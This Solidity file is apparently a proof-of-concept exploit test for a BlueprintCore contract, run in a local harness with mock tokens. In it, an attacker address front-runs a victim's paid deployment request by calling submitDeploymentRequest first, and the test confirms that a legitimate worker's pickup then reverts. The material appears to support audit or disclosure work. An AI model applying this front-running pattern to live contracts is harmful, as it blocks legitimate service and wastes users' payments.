// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_213_L00_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "https://server.example", address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        _setup();

        // Legitimate pickup before the attack must succeed.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createRequest(pidA);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Victim creates a fresh paid request; attacker front-runs and claims it.
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createRequest(pidB);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Fresh legitimate pickup on the new request must now revert.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "legit pickup after attack should revert");
    }
}
